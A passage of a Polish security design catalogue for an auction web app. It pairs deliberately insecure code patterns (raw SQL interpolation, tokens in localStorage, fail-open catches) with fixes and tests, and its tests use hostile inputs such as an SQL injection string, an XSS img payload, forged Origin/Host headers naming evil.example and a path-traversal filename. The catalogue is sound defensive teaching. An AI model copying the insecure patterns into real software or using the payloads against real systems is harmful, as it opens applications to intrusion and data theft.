# 09 - Katalog podatności: pułapki i poprawne wzorce

Dla każdej pułapki: jak łatwo ją zrobić w naszym stacku (**Źle**), jak robimy to poprawnie (**Dobrze**), dlaczego,
jakim testem to pokazujemy i gdzie leży w kodzie. To materiał do raportu (PDF §9: „wybrane rozwiązania
programistyczne … zilustrować fragmentami kodu … wyjaśnić ich działanie”) i do obrony (PDF §10).

Fragmenty są szkicami wzorca; po implementacji kolumna **Kod** wskazuje plik i wiersze w repo, a prawdziwy
fragment trafia do `fragmenty-kodu.md`. Status jak w `08-owasp-top10.md`.

Szybki indeks:

| ID | Pułapka | OWASP | Status |
|---|---|---|---|
| P01 | JWT w `localStorage` | A07, A05 | ZROBIONE |
| P02 | JWT bez przypiętego algorytmu, `iss`, `aud` | A04, A07 | ZROBIONE |
| P03 | rola z tokenu zamiast z bazy | A01 | ZROBIONE |
| P04 | IDOR: wyszukanie po samym `id` | A01 | ZROBIONE |
| P05 | endpoint bez guarda (allow by default) | A01 | ZROBIONE |
| P06 | mass assignment: `data: body` | A08, A01 | ZROBIONE |
| P07 | zwracanie encji z bazy | A01 | ZROBIONE |
| P08 | SQL injection przez `$queryRawUnsafe` / `orderBy` od klienta | A05 | ZROBIONE |
| P09 | XSS przez `dangerouslySetInnerHTML` | A05 | ZROBIONE |
| P10 | CSP z `unsafe-inline` | A05, A02 | ZROBIONE |
| P11 | CSRF przy uwierzytelnianiu ciasteczkami | A01 | ZROBIONE |
| P12 | CORS `origin: true` + `credentials` | A01, A02 | ZROBIONE |
| P13 | wyścig ofert (czytaj-potem-zapisz) | A06 | ZROBIONE |
| P14 | czas z klienta albo z zegara procesu | A06 | ZROBIONE |
| P15 | kwota płatności z klienta | A06 | ZROBIONE |
| P16 | webhook bez weryfikacji podpisu | A08 | ZROBIONE |
| P17 | brak idempotencji webhooka | A08, A10 | ZROBIONE |
| P18 | status płatności ze strony powrotu | A06 | ZROBIONE |
| P19 | upload: typ z rozszerzenia / `Content-Type` | A06 | ZROBIONE |
| P20 | upload: nazwa pliku od klienta | A01 | ZROBIONE |
| P21 | enumeracja kont w komunikatach | A07 | ZROBIONE |
| P22 | enumeracja kont przez czas odpowiedzi | A07 | ZROBIONE |
| P23 | słabe lub jawnie przechowywane tokeny | A04 | ZROBIONE |
| P24 | link resetu zbudowany z nagłówka `Host` | A07 | ZROBIONE |
| P25 | sesje żyją po zmianie hasła / blokadzie | A07 | ZROBIONE |
| P26 | porównanie sekretów operatorem `===` | A04 | NIE DOTYCZY |
| P27 | stack trace w odpowiedzi | A02, A10 | ZROBIONE |
| P28 | logowanie sekretów i całych obiektów | A09 | ZROBIONE |
| P29 | log injection | A09 | ZROBIONE |
| P30 | `trust proxy: true` i sfałszowany `X-Forwarded-For` | A02, A07 | ZROBIONE |
| P31 | konto domyślne / seed w produkcji | A07 | ZROBIONE |
| P32 | wartość awaryjna sekretu | A02, A04 | ZROBIONE |
| P33 | fail open w `catch` | A10 | ZROBIONE |
| P34 | open redirect | A01 | ZROBIONE |
| P35 | Swagger i trasy debugowe w produkcji | A02 | ZROBIONE |
| P36 | brak limitów rozmiaru, ReDoS, bomba dekompresyjna | A10 | ZROBIONE |
| P37 | autoryzacja tylko w middleware Next.js | A01, A03 | ZROBIONE |
| P38 | sekret w zmiennej `NEXT_PUBLIC_*` | A02 | ZROBIONE |
| P39 | wywołanie zewnętrznego API w transakcji | A10 | ZROBIONE |
| P40 | powtórzenie kodu TOTP, brak limitu prób | A07 | ZROBIONE |
| P41 | Czas startu transakcji zamiast czasu po blokadzie | A06 | ZROBIONE |
| P42 | Odczyt, potem zapis przy jednorazowym sekrecie | A07 | ZROBIONE |
| P43 | Wyjątek z wnętrza transakcji wycofuje zapis odrzucenia | A09, A10 | ZROBIONE |
| P44 | Limit „per użytkownik” liczony przed uwierzytelnieniem | A07 | ZROBIONE |
| P45 | Token jednorazowy w query stringu linku z e-maila | A07 | ZROBIONE |
| P46 | Promise bez obsługi po commicie | A10 | ZROBIONE |
| P47 | Reguła widoczności powielona w kilku miejscach | A01 | ZROBIONE |
| P48 | Klucz idempotencji liczony przy każdym wywołaniu | A06 | ZROBIONE |
| P49 | Pomiar czasu zdradza istnienie konta mimo identycznej odpowiedzi | A07 | ZROBIONE |
| P50 | Domyślne strony błędów frameworka łamią ścisłe CSP | A02 | ZROBIONE |
| P51 | Wylogowanie, które po wygaśnięciu access tokenu nic nie robi | A07 | ZROBIONE |
| P52 | Trasa step-up jako wyrocznia hasła | A07 | ZROBIONE |
| P53 | Licznik prób zerowany przez pierwszy składnik | A07 | ZROBIONE |
| P54 | Sekret TOTP jawnie w bazie albo szyfrowany bez uwierzytelnienia | A04 | ZROBIONE |
| P55 | Kody zapasowe: hash bez klucza, wyszukanie bez `user_id`, odczyt przed zużyciem | A04, A07 | ZROBIONE |
| P56 | Wyzwanie MFA jako przepustka bez ponownego sprawdzenia konta | A07 | ZROBIONE |
| P57 | Klient ponawia każde 401 po odświeżeniu sesji | A07 | ZROBIONE |
| P58 | Administrator wyłącza własne MFA; odzyskanie ręcznym SQL | A07 | ZROBIONE |
| P59 | Blokada konta sprawdzana przed weryfikacją, a porażka zapisywana po niej | A07 | ZROBIONE |
| P60 | Wymuszenie MFA admina, które odcina drogę do konfiguracji MFA albo jest otwarte dla nowych tras | A01, A07 | ZROBIONE |
| P61 | Odblokowanie konta, które omija weryfikację e-maila | A01 | ZROBIONE |
| P62 | Trasa chroniona bez `@Roles` traktowana jak „dowolny zalogowany” | A01 | ZROBIONE |
| P63 | Walidacja długości na tekście nieprzyciętym; przycinanie tylko w formularzu | A06, A09 | ZROBIONE |
| P64 | Wyszukiwanie `contains` bez ucieczki znaków `%` i `_` | A05 | ZROBIONE |
| P65 | Stan konta sprawdzony tylko w guardzie: operacja w locie mija się z blokadą konta | A01, A06 | ZROBIONE |
| P66 | `@IsOptional` na polu edycji przepuszcza `null` do kolumny `NOT NULL` | A05, A10 | ZROBIONE |
| P67 | Globalny limit współbieżności bez limitu na użytkownika | A06, A10 | ZROBIONE |
| P68 | Stan płatności w polu `status`, ukryty tylko przez frontend | A01 | ZROBIONE |
| P69 | Licznik limitu trzymany w połączeniu WebSocket | A06 | ZROBIONE |
| P70 | Termin sesji płatniczej równy minimum dostawcy, liczony przed wywołaniem | A10 | ZROBIONE |
| P71 | Alert bezpieczeństwa wysyłany z miejsca zapisu zdarzenia | A09 | ZROBIONE |
| P72 | Zablokowana aukcja z nadal otwartą płatnością | A06 | ZROBIONE |
| P73 | Osobny błąd dla niepotwierdzonego konta zdradza, czy adres był wolny | A07 | ZROBIONE |
| P74 | Nowy link z e-maila unieważnia poprzedni, więc obcy blokuje odzyskanie konta | A07 | ZROBIONE |
| P75 | Nowa sesja płatnicza bez sprawdzenia, czy poprzednia nie została opłacona | A06 | ZROBIONE |
| P76 | Stan konta sprawdzony przed wolnym hashowaniem, a sesja założona po nim | A07 | ZROBIONE |
| P77 | Limit żądań na pełny adres IPv6 | A07 | ZROBIONE |
| P78 | Wspólny budżet e-maili zużywany przez rejestracje | A09 | ZROBIONE |
| P79 | Menedżer pakietów w obrazie uruchomieniowym | A03 | ZROBIONE |
| P80 | Kopia odtwarzana wprost na żywą bazę, ze starymi sesjami | A08 | ZROBIONE |
| P81 | Dane użytkownika wklejane do polecenia administratora | A05 | ZROBIONE |

---

### P01 - JWT w `localStorage`
**Źle:** `localStorage.setItem('token', res.accessToken)`. Każdy skrypt na stronie (XSS, złośliwa zależność
frontu) odczyta token i wyśle go atakującemu.
**Dobrze:** backend ustawia `__Host-gx_access` z `httpOnly: true, secure: true, sameSite: 'strict', path: '/'`;
frontend w ogóle nie widzi tokenu (D3).
**Test:** e2e: odpowiedź `/auth/login` nie zawiera tokenu w ciele; nagłówek `Set-Cookie` ma `HttpOnly; Secure; SameSite=Strict`.
**Kod:** `backend/src/auth/auth.cookies.ts` (`httpOnly`, `secure`, `sameSite: strict`, prefiksy `__Host-`/`__Secure-`); `backend/test/auth.e2e-spec.ts` V06

### P02 - JWT bez przypiętego algorytmu, `iss`, `aud`
**Źle:** `jwt.verify(token, secret)` bez opcji; sekret `"secret"`; brak sprawdzenia, do czego token służy
(token wyzwania MFA działa jako sesja).
**Dobrze:** `jwtService.verifyAsync(token, { algorithms: ['HS256'], issuer: 'golabex', audience: 'golabex-api' })`;
token wyzwania MFA ma `audience: 'golabex-mfa'` i nie przejdzie jako sesja; sekret ≥ 32 bajty walidowany przy starcie.
**Test:** token z `alg: none`, z innym `aud`, przeterminowany, podpisany innym sekretem → 401.
**Kod:** `backend/src/auth/auth.module.ts` (`verifyOptions`), `backend/src/common/auth/jwt-auth.guard.ts` (`verify`), `backend/src/config/app-config.ts` (`MIN_JWT_SECRET_BYTES`), `backend/src/auth/sessions.service.ts` (`issueMfaChallenge`, `verifyMfaChallenge`: `audience: 'golabex-mfa'`); `backend/test/auth.e2e-spec.ts` V07, `backend/test/mfa.e2e-spec.ts` V20 (wyzwanie odrzucone jako access token, access token odrzucony jako wyzwanie)

### P03 - Rola z tokenu zamiast z bazy
**Źle:** `if (payload.role === 'ADMIN')`: po odebraniu roli lub blokadzie konta token działa do wygaśnięcia.
**Dobrze:** guard pobiera użytkownika i sesję z bazy; `request.user = { id, role, status, sessionId, mfa }` z bazy (D3).
**Test:** zablokuj użytkownika → jego następne żądanie z ważnym tokenem → 401.
**Kod:** `backend/src/common/auth/jwt-auth.guard.ts` (sesja i użytkownik z bazy, `status === ACTIVE`, sesja nieodwołana); `backend/test/auth.e2e-spec.ts` V08

### P04 - IDOR: wyszukanie po samym `id`
**Źle:**
```ts
return this.prisma.auction.update({ where: { id }, data: dto });
```
**Dobrze:**
```ts
const result = await this.prisma.auction.updateMany({
  where: { id, sellerId: user.id, bidCount: 0, status: 'ACTIVE' },
  data: { title: dto.title, description: dto.description },
});
if (result.count === 0) throw new NotFoundException();
```
Warunek właściciela i reguły biznesowej jest częścią zapytania, więc nie ma okna między sprawdzeniem a zapisem.
**Test:** hodowca B edytuje aukcję hodowcy A → 404, aukcja bez zmian.
**Kod:** `backend/src/auctions/editable-auction.ts` (`lockEditableAuction`: `WHERE id AND seller_id … FOR UPDATE`, wspólne dla
edycji, anulowania i zdjęć), `auctions.service.ts` (`publish`: warunek właściciela w `UPDATE`). Blokada wiersza zamiast
`updateMany`, bo odpowiedź ma rozróżniać 404 od 409 (`design/auctions.md` §3). Testy V03 w `auctions.e2e-spec.ts`
i `photos.e2e-spec.ts`; F16.

### P05 - Endpoint bez guarda
**Źle:** guard dodawany ręcznie na kontroler; nowy kontroler bez `@UseGuards` jest publiczny.
**Dobrze:** guardy globalne (`APP_GUARD`), wyjątek jawny `@Public()`; `RolesGuard` odrzuca chroniony endpoint bez `@Roles` (D14).
**Test:** test przechodzi po wszystkich trasach z `DiscoveryService` i sprawdza 401 bez sesji dla każdej bez `@Public()`.
**Kod:** `backend/src/common/auth/jwt-auth.guard.ts`, `backend/src/app.module.ts` (odmowa wszystkiego bez `@Public()`); `backend/test/http-baseline.e2e-spec.ts` D14, `backend/test/route-inventory.e2e-spec.ts` (każda trasa jest w `06-rest-api.md`, każda niepubliczna odpowiada 401 bez sesji)

### P06 - Mass assignment
**Źle:** `prisma.user.update({ where: { id }, data: body })`: klient dopisze `role: 'ADMIN'`.
**Dobrze:** DTO z jawną listą pól + `ValidationPipe({ whitelist: true, forbidNonWhitelisted: true })`; do Prismy
trafiają pola wybrane po nazwie.
**Test:** `PATCH /account/profile` z `{"displayName":"x","role":"ADMIN"}` → 400, rola bez zmian.
**Kod:** `backend/src/app.module.ts` (globalny `ValidationPipe`), `backend/src/auctions/auctions.dto.ts`; do Prismy trafiają pola
po nazwie (`auctions.service.ts` `create`, `update`). Testy V04 w `account.e2e-spec.ts` i `auctions.e2e-spec.ts`.

### P07 - Zwracanie encji z bazy
**Źle:** `return this.prisma.user.findUnique(...)`: w odpowiedzi `passwordHash`, `mfaSecretEnc`.
**Dobrze:** funkcja mapująca z białą listą pól (`toUserResponse`). Nowa kolumna w bazie nie wycieka sama (D17).
**Test:** snapshot kluczy odpowiedzi `/auth/me`, `/auctions/:id`; brak pól `password*`, `mfa*Secret*`, `email` innych użytkowników.
**Kod:** `backend/src/auctions/auctions.view.ts` (jawne `select` i mapowanie), tak samo widoki kont i wniosków. Testy V05:
`auctions.view.spec.ts` (dokładny zbiór kluczy), `admin-users.e2e-spec.ts`; VE24: odpowiedzi bez kluczy storage.

### P08 - SQL injection
**Źle:**
```ts
prisma.$queryRawUnsafe(`SELECT * FROM auctions WHERE title ILIKE '%${q}%' ORDER BY ${sort}`);
```
**Dobrze:** API Prismy (`contains`, `mode: 'insensitive'`) albo `prisma.$queryRaw\`… WHERE title ILIKE ${'%' + q + '%'}\``
(tagged template = parametry); `sort` jako enum mapowany na stały `orderBy`.
**Test:** `?q=' OR 1=1 --` zwraca 0 wyników zamiast wszystkich; `?sort=password_hash` → 400; test grep: brak `Unsafe(` w `src/`.
**Kod:** `backend/src/auctions/auctions.service.ts` (`titleOrRingSearch`, `CATALOG_ORDER`: enum → stały `orderBy`),
`auctions.dto.ts` (`CatalogQueryDto`). Testy V33: `auctions.e2e-spec.ts`, `backend/src/prisma/raw-sql.spec.ts` (brak `Unsafe`
i `Prisma.raw` w źródłach); znaki wzorca `LIKE`: P64.

### P09 - XSS przez `dangerouslySetInnerHTML`
**Źle:** `<div dangerouslySetInnerHTML={{ __html: auction.description }} />` „żeby działały nowe linie”.
**Dobrze:** `<p className="whitespace-pre-line">{auction.description}</p>`: React escapuje, CSS obsługuje nowe linie.
**Test:** aukcja z opisem `<img src=x onerror=alert(1)>` wyświetla tekst; `scripts/eslint-rules.test.mjs` VX06.
**Kod:** `eslint.config.mjs` (`no-restricted-syntax`: `dangerouslySetInnerHTML` jako atrybut i jako pole obiektu, przypisanie do `innerHTML`/`outerHTML`,
`insertAdjacentHTML`); V32: ładunki w tytule i opisie aukcji
widoczne jako tekst (`/qa` 2026-12-25)

### P10 - CSP z `unsafe-inline`
**Źle:** `script-src 'self' 'unsafe-inline'`: każdy wstrzyknięty `<script>` się wykona, CSP nic nie daje.
**Dobrze:** nonce generowany w `proxy.ts` per żądanie, `script-src 'self' 'nonce-…' 'strict-dynamic'` (D18).
**Test:** e2e nagłówka CSP na stronie głównej; ręcznie: wstrzyknięty skrypt blokowany (konsola przeglądarki, `/qa`).
**Kod:** `frontend/proxy.ts`, `frontend/lib/csp.ts` (`img-src` z originem `SUPABASE_URL` tylko `https:`, test `csp.test.ts`), `frontend/app/not-found.tsx`, `error.tsx`, `global-error.tsx`; ręcznie `/browse` bez naruszeń CSP (D18 p.5); e2e nagłówka frontu w E8

### P11 - CSRF
**Źle:** ciasteczko sesji `SameSite=None` albo bez `SameSite` w starszych przeglądarkach + brak sprawdzenia Origin.
**Dobrze:** `SameSite=Strict` + `OriginGuard` + tylko JSON (D4).
**Test:** `POST /auctions/:id/bids` z `Origin: https://evil.example` → 403 `ORIGIN_REJECTED` + zdarzenie w dzienniku; bez `Origin` → 403.
**Kod:** `backend/src/auth/auth.cookies.ts` (`SameSite=Strict`), `backend/src/common/auth/origin.guard.ts`, `backend/src/common/http/json-only.middleware.ts`; `backend/test/http-baseline.e2e-spec.ts` D4, VE17. Test na trasie ofert dochodzi w E3

### P12 - CORS `origin: true` + `credentials`
**Źle:** `app.enableCors({ origin: true, credentials: true })`: każda strona może czytać odpowiedzi z sesją ofiary.
**Dobrze:** CORS wyłączony, jeden origin przez Caddy (D2).
**Test:** żądanie z `Origin: https://evil.example` nie dostaje `Access-Control-Allow-Origin`.
**Kod:** brak `enableCors` w `backend/src/main.ts` i `backend/src/app.setup.ts`; `backend/test/auth.e2e-spec.ts` V12

### P13 - Wyścig ofert
**Źle:**
```ts
const auction = await prisma.auction.findUnique({ where: { id } });
if (amount < auction.currentPrice + step) throw ...;
await prisma.bid.create(...); await prisma.auction.update(...);
```
Dwie oferty czytają tę samą cenę i obie przechodzą.
**Dobrze:** `prisma.$transaction(async (tx) => { await tx.$queryRaw\`SELECT … FROM auctions WHERE id = ${id} FOR UPDATE\`; … })` (D9).
**Test:** 20 równoległych ofert od różnych użytkowników → `current_price` = maks. przyjęta, każda przyjęta ≥ poprzednia + krok.
**Kod:** `backend/src/bids/place-bid.ts` (`placeBid`); test V24 i VE22 w `backend/test/bids.e2e-spec.ts` (bez `FOR UPDATE` padają).

### P14 - Czas z klienta albo z zegara procesu
**Źle:** `if (new Date(dto.clientTime) < auction.endsAt)` albo `Date.now()` w procesie z dryfującym zegarem.
**Dobrze:** porównanie z `clock_timestamp()` bazy odczytanym **po** uzyskaniu blokady (`now()` to czas startu transakcji, więc
oferta czekająca na blokadę miałaby czas sprzed końca aukcji); `endsAt` przy tworzeniu walidowany względem czasu serwera (D9).
**Test:** oferta 1 s po `ends_at` (ustawionym w teście w bazie) → 409 `AUCTION_ENDED`, nawet zanim harmonogram zamknie aukcję.
**Kod:** `backend/src/bids/place-bid.ts`; testy VE01 ×2 i V22 w `backend/test/bids.e2e-spec.ts`.

### P15 - Kwota płatności z klienta
**Źle:** `stripe.checkout.sessions.create({ line_items: [{ price_data: { unit_amount: body.amount } }] })`.
**Dobrze:** kwota z `payments.amount`; klient wysyła tylko id aukcji (D12).
**Test:** V28 w `backend/test/checkout.e2e-spec.ts`: `amount: 200` w ciele nic nie zmienia, do Stripe idzie 7500 z bazy (endpoint nie czyta ciała).
**Kod:** `backend/src/payments/checkout.service.ts` (`prepare`, `currentAttempt`), `stripe.gateway.ts` (`createSession`); F21

### P16 - Webhook bez weryfikacji podpisu
**Źle:** `@Post('webhook') handle(@Body() event)`: każdy wyśle `checkout.session.completed`. Częsty błąd pośredni:
podpis nie przechodzi, bo body zostało sparsowane przez JSON parser, więc ktoś „tymczasowo” wyłącza weryfikację.
**Dobrze:** `NestFactory.create(AppModule, { rawBody: true })`, `stripe.webhooks.constructEvent(req.rawBody, signature, secret)`;
błąd → 400 + zdarzenie `HIGH` (D12).
**Test:** zdarzenie bez podpisu, ze złym podpisem, z podpisem sprzed 10 min → 400, płatność bez zmian; poprawne (`stripe.webhooks.generateTestHeaderString`) → 200. V26 w `backend/test/stripe-webhook.e2e-spec.ts`.
**Kod:** `backend/src/payments/stripe-webhook.controller.ts`, `stripe.gateway.ts` (`verifiedEvent`); F22

### P17 - Brak idempotencji webhooka
**Źle:** to samo zdarzenie dostarczone dwa razy (Stripe ponawia) → podwójne przetworzenie, dwa e-maile, wyścig statusów.
**Dobrze:** `INSERT INTO stripe_events (id)` w tej samej transakcji co zmiana płatności; konflikt klucza = pominięcie (D12).
**Test:** to samo zdarzenie dwa razy → jedna zmiana stanu, drugie wywołanie 200 bez efektu; V27, także pięć dostaw naraz i ponowienie po 503.
**Kod:** `backend/src/payments/stripe-webhook.service.ts` (`once`: `skipDuplicates` i liczba wstawionych wierszy); F22

### P18 - Status płatności ze strony powrotu
**Źle:** strona `/payment/success?auctionId=…` woła `PATCH /payments/:id { status: 'PAID' }`.
**Dobrze:** strona powrotu tylko odpytuje status; zmienia go wyłącznie webhook (D12).
**Test:** VX25 (`frontend/lib/payments.test.ts`): „Payment received” tylko przy `PAID` z serwera; inwentarz tras nie ma innego
endpointu zmieniającego status płatności.
**Kod:** `frontend/lib/payments.ts`, `frontend/app/(buying)/account/won/page.tsx`; status zmienia tylko `stripe-webhook.service.ts` (`complete`)

### P19 - Upload: typ z rozszerzenia / `Content-Type`
**Źle:** `if (file.mimetype === 'image/jpeg')`: nagłówek ustawia klient; `evil.html` z `Content-Type: image/jpeg`.
**Dobrze:** sygnatura bajtów (`FF D8 FF`, `89 50 4E 47`, `RIFF….WEBP`) + dekodowanie i przekodowanie przez `sharp`;
co się nie zdekoduje jako obraz, odpada (D11).
**Test:** HTML z `Content-Type: image/jpeg` → 415; SVG → 415; JPEG z EXIF GPS → zapisany WebP bez metadanych; obraz 20 000 × 20 000 px → 413/415.
**Kod:** `backend/src/auctions/image.ts` (`hasImageSignature`, `toWebp`); testy V29, V30, V31 w `photos.e2e-spec.ts`
i `image.spec.ts`; F17

### P20 - Upload: nazwa pliku od klienta
**Źle:** `storage.upload(\`${auctionId}/${file.originalname}\`)`: `../../`, nadpisanie cudzych plików, XSS w nazwie.
**Dobrze:** klucz `${auctionId}/${randomUUID()}.webp` generowany przez serwer (D11).
**Test:** plik o nazwie `../../x.webp` zapisany pod kluczem UUID.
**Kod:** `backend/src/auctions/photos.service.ts` (`uploadAll`: `${auctionId}/${randomUUID()}.webp`; `originalname` nie jest nigdzie
czytane, typ `UploadedFile` ma tylko `buffer`); test V29 z nazwą `../../x.webp` w `photos.e2e-spec.ts`

### P21 - Enumeracja kont w komunikatach
**Źle:** „Email already registered”, „No account with this email”, „Wrong password”.
**Dobrze:** rejestracja i reset zawsze `202` z tym samym tekstem; logowanie zawsze `Invalid email or password` (D30).
**Test:** odpowiedzi dla istniejącego i nieistniejącego e-maila są identyczne (status, ciało).
**Kod:** `backend/src/auth/auth.service.ts` (`register`, `login`, `forgotPassword`: ta sama odpowiedź); `backend/test/auth.e2e-spec.ts` V13. Osobny błąd dla konta niepotwierdzonego
też jest wyciekiem, nawet po poprawnym haśle: P73

### P22 - Enumeracja kont przez czas odpowiedzi
**Źle:** gdy użytkownika nie ma, odpowiedź wraca od razu; gdy jest, po ~50 ms liczenia Argon2id.
**Dobrze:** gdy użytkownika nie ma, `argon2.verify(DUMMY_HASH, password)` (D5) **i** dolny próg czasu odpowiedzi 300 ms (D45), bo
sama atrapa zostawia różnicę z pracy w bazie.
**Test:** V14 (odpowiedź nie wcześniej niż próg) i pomiar median przed i po zmianie (`12-weryfikacja.md` §3.9).
**Kod:** `backend/src/auth/passwords.service.ts` (`dummyHash`, `verifyAgainstDummy`), `backend/src/common/http/response-floor.ts`,
`backend/src/auth/auth.controller.ts`; ograniczenie pod obciążeniem: SD27

### P23 - Słabe lub jawnie przechowywane tokeny
**Źle:** `Math.random().toString(36)` jako token resetu; token zapisany w bazie jawnie (wyciek bazy = przejęcie kont).
**Dobrze:** `randomBytes(32).toString('base64url')` do e-maila, w bazie `sha256(token)`; wyszukanie po hashu (D3).
**Test:** kolumna zawiera 32-bajtowy hash, nie token; token użyty drugi raz → 400; po 30 min → 400.
**Kod:** `backend/src/auth/tokens.ts` (`randomBytes(32)`, `sha256`); `backend/test/auth.e2e-spec.ts` V18

### P24 - Link resetu z nagłówka `Host`
**Źle:** `` `https://${req.headers.host}/reset?token=…` ``: atakujący wysyła reset ofiary z `Host: evil.example`
i dostaje token, gdy ofiara kliknie.
**Dobrze:** link z `APP_ORIGIN` z konfiguracji (D22).
**Test:** `POST /auth/forgot-password` z `Host: evil.example` → e-mail (mock) zawiera `APP_ORIGIN`.
**Kod:** `backend/src/mail/mail.templates.ts` (link z `appOrigin`), `backend/src/config/app-config.ts` (`APP_ORIGIN` wymagany); `backend/test/auth.e2e-spec.ts` V19

### P25 - Sesje żyją po zmianie hasła / blokadzie
**Źle:** zmiana hasła nic nie robi z istniejącymi refresh tokenami: złodziej sesji zostaje w środku.
**Dobrze:** `UPDATE sessions SET revoked_at = now() WHERE user_id = … AND revoked_at IS NULL` przy zmianie/resecie
hasła i blokadzie (D3, D29).
**Test:** dwie sesje, zmiana hasła w jednej → druga dostaje 401 przy następnym żądaniu i przy refresh.
**Kod:** `backend/src/auth/sessions.service.ts` (`revokeAll`), `backend/src/auth/auth.service.ts` (`resetPassword`), `backend/src/common/auth/jwt-auth.guard.ts` (status konta przy każdym żądaniu); `backend/test/auth.e2e-spec.ts` V10, V08. Włączenie i wyłączenie MFA unieważnia inne sesje (`sessions.service.ts` `revokeOthers`; `backend/test/mfa.e2e-spec.ts` VE29), `--reset-mfa` wszystkie (`admin-cli.e2e-spec.ts` VE27). Zmiana hasła zalogowanego użytkownika w E3 (`design/auth.md` §8), blokada przez admina: `admin-accounts.service.ts` (E3, VE32)

### P26 - Porównanie sekretów operatorem `===`
**Źle:** `if (code === expected)`: czas porównania zależy od liczby zgodnych znaków.
**Dobrze:** `crypto.timingSafeEqual` na buforach równej długości (kody zapasowe porównujemy przez hash, więc
wyszukanie i tak idzie po hashu).
Status: NIE DOTYCZY własnego kodu, bo nigdzie nie porównujemy sekretu sami: tokeny e-mail, refresh i kody zapasowe wyszukujemy po hashu
w bazie, hasło porównuje `argon2.verify`, kod TOTP `otplib`, podpis webhooka biblioteka Stripe, podpis JWT `@nestjs/jwt`.

### P27 - Stack trace w odpowiedzi
**Źle:** domyślny handler w trybie dev zwraca `stack`, nazwę tabeli, treść błędu Prismy (`Unique constraint failed on the fields: (email)`).
**Dobrze:** globalny filtr: znane wyjątki → kod i bezpieczny komunikat, reszta → 500 + `requestId`; szczegóły tylko w logu (D19).
**Test:** wymuszony błąd w serwisie → odpowiedź bez `stack`, `prisma`, nazw tabel.
**Kod:** `backend/src/common/errors/all-exceptions.filter.ts`; `backend/test/http-baseline.e2e-spec.ts` V34

### P28 - Logowanie sekretów i całych obiektów
**Źle:** `logger.info({ body: req.body })` przy logowaniu (hasło w logach), `logger.debug(config)`.
**Dobrze:** pino z `redact: ['req.headers.cookie', 'req.headers.authorization', 'req.headers["stripe-signature"]', '*.password', '*.newPassword', '*.currentPassword', '*.token', '*.code', '*.secret']`, logujemy wybrane pola (D15).
**Test:** logowanie z hasłem `CanaryPassw0rd!` → przechwycone logi nie zawierają tego ciągu.
**Kod:** `backend/src/common/logging/logger.options.ts` (`REDACTED_PATHS`, także `res.headers["set-cookie"]`); `backend/test/auth.e2e-spec.ts` V35

### P29 - Log injection
**Źle:** `logger.warn('Failed login for ' + email)`: e-mail z `\n` dopisuje fałszywe linie do logu tekstowego.
**Dobrze:** logi JSON, wartość jako pole: `logger.warn({ email }, 'login_failed')` (D15).
**Kod:** `backend/src/common/logging/logger.options.ts` (pino JSON, wartości jako pola, ścieżka bez query)

### P30 - `trust proxy: true` i sfałszowany `X-Forwarded-For`
**Źle:** `app.set('trust proxy', true)`: klient ustawia `X-Forwarded-For: 1.2.3.4`, każde żądanie ma „nowe IP”,
throttling i blokada po IP nie działają.
**Dobrze:** `trust proxy` = `1` (ufamy dokładnie jednemu hopowi: Caddy); Caddy nadpisuje nagłówek (D30).
**Test:** 6 prób logowania z różnymi `X-Forwarded-For` → szósta 429.
**Kod:** `backend/src/app.setup.ts` (`trust proxy` 1), `caddy/Caddyfile` (Caddy domyślnie ignoruje przychodzący `X-Forwarded-For` i wpisuje adres klienta); blokada konta nie zależy od IP: `backend/test/auth.e2e-spec.ts` V15 (pięć prób z różnych IP blokuje konto). Test przez Caddy z podrobionym nagłówkiem: ręcznie 2026-12-26 (VX27), kolejne logowania z różnymi `X-Forwarded-For` → 429

### P31 - Konto domyślne / seed w produkcji
**Źle:** migracja tworzy `admin@golabex.local` / `admin123`.
**Dobrze:** admin tylko z CLI z hasłem podanym przy uruchomieniu; `seed-dev` kończy się błędem przy `NODE_ENV=production` (D13).
**Test:** VX03 (`NODE_ENV=production` → odmowa), VE27.
**Kod:** `backend/src/cli/dev-seed.service.ts`, `seed-dev.ts`, `create-admin.ts`; żadna migracja nie tworzy konta

### P32 - Wartość awaryjna sekretu
**Źle:** `secret: process.env.JWT_SECRET ?? 'dev-secret'`: brak zmiennej w produkcji = znany sekret.
**Dobrze:** schemat walidacji konfiguracji; brak lub < 32 bajtów → proces nie startuje (D19).
**Test:** start z pustym `JWT_ACCESS_SECRET` → błąd z nazwą zmiennej.
**Kod:** `backend/src/config/app-config.ts`, `backend/src/main.ts`; `app-config.spec.ts` V38, VX01

### P33 - Fail open w `catch`
**Źle:**
```ts
try { await this.verifyMfa(user, code); } catch { return true; }
```
**Dobrze:** każdy błąd weryfikacji = odmowa; wyjątek przechodzi do filtra globalnego (D19).
**Kod:** `backend/src/common/auth/jwt-auth.guard.ts` (`verify`: każdy błąd weryfikacji = 401), `backend/src/auth/auth.controller.ts` (`refresh`: błąd czyści ciasteczka i idzie dalej), `backend/src/auth/auth.service.ts` (błąd zapisu zdarzenia wycofuje transakcję); `backend/test/auth.e2e-spec.ts` A3, C1

### P34 - Open redirect
**Źle:** `router.push(searchParams.get('next'))` po logowaniu; `window.location = data.url` bez sprawdzenia.
**Dobrze:** `next` parsowany przez `new URL(next, origin)` i przyjęty tylko przy tym samym origin; URL checkout tylko z hostem
`checkout.stripe.com` (D12). Lista zakazanych prefiksów (`//`, `/\`) nie wystarcza: `/..//evil.host/` przechodził ją, a po normalizacji
stawał się `//evil.host/` (niezależny przegląd E8, D49 p.6).
**Kod:** `frontend/lib/next-path.ts` (`safeNextPath`), `frontend/app/login/page.tsx`; `frontend/lib/next-path.test.ts`. Host checkoutu: `frontend/lib/payments.ts` (`checkoutAddress`), VX24

### P35 - Swagger i trasy debugowe w produkcji
**Źle:** `SwaggerModule.setup('api/docs', …)` bez warunku: pełna mapa API dla atakującego.
**Dobrze:** tylko przy `NODE_ENV !== 'production'` (D20).
**Test:** start z `NODE_ENV=production` → `/api/docs` 404.
**Kod:** `backend/src/app.setup.ts`; `backend/test/http-baseline.e2e-spec.ts` V39

### P36 - Brak limitów rozmiaru, ReDoS, bomba dekompresyjna
**Źle:** domyślne limity, regex z zagnieżdżonymi kwantyfikatorami na danych od klienta, `sharp()` bez `limitInputPixels`.
**Dobrze:** JSON 100 KB, Multer `limits`, `@Length` przed `@Matches`, proste regexy z kotwicami, `sharp(buf, { limitInputPixels: 40_000_000 })`.
**Test:** ciało 200 KB → 413; plik 6 MB → 413.
**Kod:** `backend/src/auctions/auctions.controller.ts` (`FilesInterceptor` z `limits`), `image.ts` (`limitInputPixels` 25 Mpx),
